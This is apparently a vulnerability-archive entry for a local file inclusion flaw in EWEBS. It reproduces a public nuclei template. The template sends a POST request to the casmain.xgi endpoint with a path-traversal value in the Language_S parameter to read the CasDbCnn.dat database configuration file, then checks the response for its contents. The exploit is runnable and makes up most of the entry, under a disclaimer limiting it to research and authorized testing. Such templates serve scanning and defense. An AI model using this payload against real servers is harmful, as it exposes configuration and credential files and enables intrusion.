---
title: 'ewebs-arbitrary-file-reading: EWEBS - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ewebs
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ewebs-arbitrary-file-reading.yaml
biupoc_url: https://poc.biu.life/ti/tRF_iZw80Zf0xDYxfgIUhictZA3SiJnvtsYMJDAWIXtHX_KPHNdCjRmBw1nUzx0SPTHqAQ39Q-7Gd5HmL-JNza4BB3XiKAGMeqKUxr3EDoTL
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ewebs-arbitrary-file-reading.yaml
- https://s4e.io/tools/ewebs-local-file-inclusion
- https://github.com/emadshanab/goby-poc/blob/main/nsoft-EWEBS-casmain.xgi-File-Read.json
---

# ewebs-arbitrary-file-reading: EWEBS - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tRF_iZw80Zf0xDYxfgIUhictZA3SiJnvtsYMJDAWIXtHX_KPHNdCjRmBw1nUzx0SPTHqAQ39Q-7Gd5HmL-JNza4BB3XiKAGMeqKUxr3EDoTL) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ewebs
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

EWEBS is vulnerable to local file inclusion and allows remote attackers to disclose the content of locally stored files via the 'Language_S' parameter supplied to the 'casmain.xgi' endpoint.

## PoC

```yaml
id: ewebs-arbitrary-file-reading

info:
  name: EWEBS - Local File Inclusion
  author: pikpikcu
  severity: high
  description: EWEBS is vulnerable to local file inclusion and allows remote attackers to disclose the content of locally stored files via the 'Language_S' parameter supplied to the 'casmain.xgi' endpoint.
  reference:
    - http://wiki.peiqi.tech/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E6%9E%81%E9%80%9AEWEBS/%E6%9E%81%E9%80%9AEWEBS%20casmain.xgi%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: ewebs,lfi,vuln

http:
  - method: POST
    path:
      - '{{BaseURL}}/casmain.xgi'

    headers:
      Content-Type: application/x-www-form-urlencoded

    body: "Language_S=../../Data/CONFIG/CasDbCnn.dat"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "[Edition]"
          - "[LocalInfo]"
        condition: and
        part: body

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205360d067bd026618934254ddf9db7c5c35246b002ab8f42261570d0742e59145022100d5dcf9b5149eb0d3993fb7c77aa080ed19913633c296c2f1d2098d81bfe3664d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ewebs-arbitrary-file-reading-ewebs-local-file-inclusion.yaml`](../../pocs/2025/2025_ewebs-arbitrary-file-reading-ewebs-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ewebs-arbitrary-file-reading.yaml
- https://s4e.io/tools/ewebs-local-file-inclusion
- https://github.com/emadshanab/goby-poc/blob/main/nsoft-EWEBS-casmain.xgi-File-Read.json
